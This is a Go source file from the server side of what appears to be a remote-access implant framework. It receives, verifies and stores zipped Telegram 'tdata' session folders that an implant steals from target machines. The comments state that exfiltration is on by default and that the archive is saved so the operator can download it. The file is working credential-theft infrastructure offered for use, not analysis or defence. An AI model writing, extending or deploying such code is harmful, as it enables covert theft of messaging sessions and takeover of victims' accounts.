package server

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path"
	"strings"
	"time"

	"github.com/r0si/zshell/internal/db"
)

// telegram_pack auto-exfil staging.
//
// With exfil enabled (the default; `keep` turns it off) the implant archives
// tdata on the target and then streams the zip back as "upload"-typed results
// chained by the per-task file-chain MAC. Each such result for a telegram_pack
// task is staged here in memory (never on disk, never in the task row);
// contiguous, MAC-verified chunks are appended. The task's terminal manifest
// result (type telegram_pack) is the commit point: it must declare exfil, match
// the staged byte count and archive file name, and only then is the archive
// written atomically to <data_dir>/uploads/<agent>/<filename>. Any failure
// drops the staged bytes and fails the task honestly.
const (
	maxTelegramPackArchiveBytes = 64 << 20
	telegramPackStageTTL        = 10 * time.Minute
)

// stagedArchive is the in-memory staging entry for one telegram_pack task's
// streamed archive. The implant sends "upload"-typed results chained by the
// per-task file-chain MAC; contiguous, verified chunks are appended here, and
// the task's terminal manifest result is the commit point that writes the
// assembled zip into <data_dir>/uploads/<agent>/<filename>. Any gap, non-zero
// first offset, filename change, MAC failure, oversize aggregate or stale
// entry fails closed and drops the staged bytes; nothing touches disk until
// the manifest arrives.
type stagedArchive struct {
	agentID  string
	filename string
	buf      []byte
	chunks   int
	updated  time.Time
}

// telegramPackManifest mirrors the JSON result emitted by the implant's
// telegram_pack task.
type telegramPackManifest struct {
	Source      string   `json:"source"`
	ArchivePath string   `json:"archive_path"`
	Size        int64    `json:"size"`
	Entries     int      `json:"entries"`
	Unreadable  int      `json:"unreadable"`
	Truncated   bool     `json:"truncated"`
	Errors      []string `json:"errors"`
	ElapsedMS   int64    `json:"elapsed_ms"`
	Exfil       bool     `json:"exfil"`
}

// safeArchiveBase returns the basename for a path reported by the implant,
// accepting either separator style, or "" when it is not a single clean name.
func safeArchiveBase(raw string) string {
	p := strings.TrimSpace(strings.ReplaceAll(raw, "\\", "/"))
	if p == "" {
		return ""
	}
	base := path.Base(p)
	if base == "" || base == "." || base == ".." || base == "/" {
		return ""
	}
	if strings.ContainsAny(base, "/\\\x00") {
		return ""
	}
	safe := sanitizeFilename(base)
	if safe == "" || safe != base {
		return ""
	}
	return safe
}

// stageTelegramPackChunk validates and appends one upload-typed archive chunk
// for a telegram_pack task. It is strictly contiguous (offset == bytes staged
// so far) and requires a chain MAC; an exact retry of the last chunk is an
// acknowledged no-op. It never touches disk.
func (s *Server) stageTelegramPackChunk(agentID string, task *db.Task, r taskResult, now time.Time) error {
	if task == nil {
		return fmt.Errorf("telegram_pack: missing task")
	}
	if r.MAC == "" {
		return fmt.Errorf("telegram_pack: archive chunk is missing its chain MAC")
	}
	encodingName := strings.ToLower(strings.TrimSpace(r.Encoding))
	if encodingName != "" && encodingName != "base64" {
		return fmt.Errorf("telegram_pack: archive chunk encoding %q is not base64", r.Encoding)
	}
	data, err := base64.StdEncoding.DecodeString(r.Output)
	if err != nil {
		return fmt.Errorf("telegram_pack: archive chunk base64 decode: %w", err)
	}
	if len(data) == 0 {
		return fmt.Errorf("telegram_pack: archive chunk is empty")
	}
	if len(data) > maxTelegramPackArchiveBytes {
		return fmt.Errorf("telegram_pack: archive chunk %d bytes exceeds the %d byte staging cap", len(data), maxTelegramPackArchiveBytes)
	}
	filename := safeArchiveBase(r.Filename)
	if filename == "" {
		return fmt.Errorf("telegram_pack: archive chunk filename %q is not a safe base name", r.Filename)
	}

	s.stagedArchiveMu.Lock()
	defer s.stagedArchiveMu.Unlock()
	if s.stagedArchives == nil {
		s.stagedArchives = make(map[uint]*stagedArchive)
	}
	for id, stale := range s.stagedArchives {
		if now.Sub(stale.updated) > telegramPackStageTTL {
			delete(s.stagedArchives, id)
		}
	}
	staged := s.stagedArchives[task.ID]
	if staged != nil && staged.agentID != agentID {
		return fmt.Errorf("telegram_pack: staged archive belongs to another agent")
	}
	// Exact retry of a chunk already staged (the reply was lost): the server
	// already holds those bytes and the chain state; acknowledge without
	// appending or re-verifying against the advanced chain.
	if staged != nil && r.Offset < int64(len(staged.buf)) && r.Offset >= 0 {
		end := r.Offset + int64(len(data))
		if end <= int64(len(staged.buf)) && string(staged.buf[r.Offset:end]) == string(data) && staged.filename == filename {
			return nil
		}
	}
	if staged != nil && staged.filename != filename {
		return fmt.Errorf("telegram_pack: archive filename changed from %q to %q", staged.filename, filename)
	}
	if r.Offset != int64(len(staged.bufOrNil())) {
		stagedLen := int64(0)
		if staged != nil {
			stagedLen = int64(len(staged.buf))
		}
		return fmt.Errorf("telegram_pack: archive chunk offset %d does not continue the staged %d bytes", r.Offset, stagedLen)
	}
	// Verify the chain link before touching the staging buffer; a mismatch
	// poisons the chain server-side, so fail closed on the next chunk too.
	if err := s.verifyAndCommitChain(agentID, task.ID, r.MAC, data); err != nil {
		return fmt.Errorf("telegram_pack: archive chunk integrity: %w", err)
	}
	if staged == nil {
		staged = &stagedArchive{agentID: agentID, filename: filename}
		s.stagedArchives[task.ID] = staged
	}
	if int64(len(staged.buf))+int64(len(data)) > maxTelegramPackArchiveBytes {
		delete(s.stagedArchives, task.ID)
		return fmt.Errorf("telegram_pack: archive exceeds the %d byte staging cap", maxTelegramPackArchiveBytes)
	}
	staged.buf = append(staged.buf, data...)
	staged.chunks++
	staged.updated = now
	return nil
}

func (a *stagedArchive) bufOrNil() []byte {
	if a == nil {
		return nil
	}
	return a.buf
}

// takeTelegramPackArchive removes and returns the staged archive for taskID.
func (s *Server) takeTelegramPackArchive(taskID uint) *stagedArchive {
	s.stagedArchiveMu.Lock()
	defer s.stagedArchiveMu.Unlock()
	staged := s.stagedArchives[taskID]
	delete(s.stagedArchives, taskID)
	return staged
}

// dropTelegramPackArchive discards any staged bytes for taskID.
func (s *Server) dropTelegramPackArchive(taskID uint) {
	s.stagedArchiveMu.Lock()
	delete(s.stagedArchives, taskID)
	s.stagedArchiveMu.Unlock()
}

// finishTelegramPackArchive is the commit point for a telegram_pack task. With
// no staged archive it accepts a keep-mode manifest (exfil false) unchanged and
// rejects a manifest that claimed exfil without chunks. With staged bytes it
// validates the manifest against them and writes the archive atomically to the
// uploads store, annotating the stored manifest with the relative stored_path
// and stored_bytes so the operator can locate and download it.
func (s *Server) finishTelegramPackArchive(agentID string, task *db.Task, r *taskResult) error {
	staged := s.takeTelegramPackArchive(task.ID)
	var man telegramPackManifest
	manifestOK := json.Unmarshal([]byte(r.Output), &man) == nil
	if staged == nil {
		if manifestOK && man.Exfil {
			return fmt.Errorf("telegram_pack: manifest requested exfil but no archive chunks were staged")
		}
		return nil
	}
	if !manifestOK {
		return fmt.Errorf("telegram_pack: archive chunks were staged but the manifest is not valid JSON")
	}
	if !man.Exfil {
		return fmt.Errorf("telegram_pack: archive chunks were staged but the manifest did not mark exfil")
	}
	if man.Size != int64(len(staged.buf)) {
		return fmt.Errorf("telegram_pack: manifest declares %d archive bytes but %d were staged", man.Size, len(staged.buf))
	}
	base := safeArchiveBase(man.ArchivePath)
	if base == "" || base != staged.filename {
		return fmt.Errorf("telegram_pack: manifest archive %q does not match staged archive %q", man.ArchivePath, staged.filename)
	}
	root, err := s.uploadsRootDir()
	if err != nil {
		return fmt.Errorf("telegram_pack: %v", err)
	}
	agentDir := safeJoin(root, agentID)
	if agentDir == "" {
		return fmt.Errorf("telegram_pack: invalid agent id")
	}
	if err := os.MkdirAll(agentDir, 0700); err != nil {
		return fmt.Errorf("telegram_pack: create uploads dir: %v", err)
	}
	dst := safeJoin(agentDir, base)
	if dst == "" {
		return fmt.Errorf("telegram_pack: invalid archive destination")
	}
	tmp, err := os.CreateTemp(agentDir, ".telegram-pack-*.tmp")
	if err != nil {
		return fmt.Errorf("telegram_pack: create staging file: %v", err)
	}
	tmpName := tmp.Name()
	cleanup := func() {
		_ = tmp.Close()
		_ = os.Remove(tmpName)
	}
	if _, werr := tmp.Write(staged.buf); werr != nil {
		cleanup()
		return fmt.Errorf("telegram_pack: write archive: %v", werr)
	}
	if serr := tmp.Sync(); serr != nil {
		cleanup()
		return fmt.Errorf("telegram_pack: sync archive: %v", serr)
	}
	if cerr := tmp.Close(); cerr != nil {
		_ = os.Remove(tmpName)
		return fmt.Errorf("telegram_pack: close archive: %v", cerr)
	}
	if rerr := os.Rename(tmpName, dst); rerr != nil {
		_ = os.Remove(tmpName)
		return fmt.Errorf("telegram_pack: store archive: %v", rerr)
	}
	// Annotate the manifest so the operator-visible result points at the file.
	if fields, ferr := decodeJSONObject(r.Output); ferr == nil {
		// Operator-facing label relative to data_dir (not a file operation).
		fields["stored_path"] = path.Join("uploads", agentID, base)
		fields["stored_bytes"] = len(staged.buf)
		if encoded, merr := json.Marshal(fields); merr == nil {
			r.Output = string(encoded)
		}
	}
	return nil
}

// decodeJSONObject decodes a JSON object into untyped fields, preserving the
// existing keys for re-encoding.
func decodeJSONObject(raw string) (map[string]any, error) {
	var fields map[string]any
	if err := json.Unmarshal([]byte(raw), &fields); err != nil {
		return nil, err
	}
	if fields == nil {
		fields = map[string]any{}
	}
	return fields, nil
}
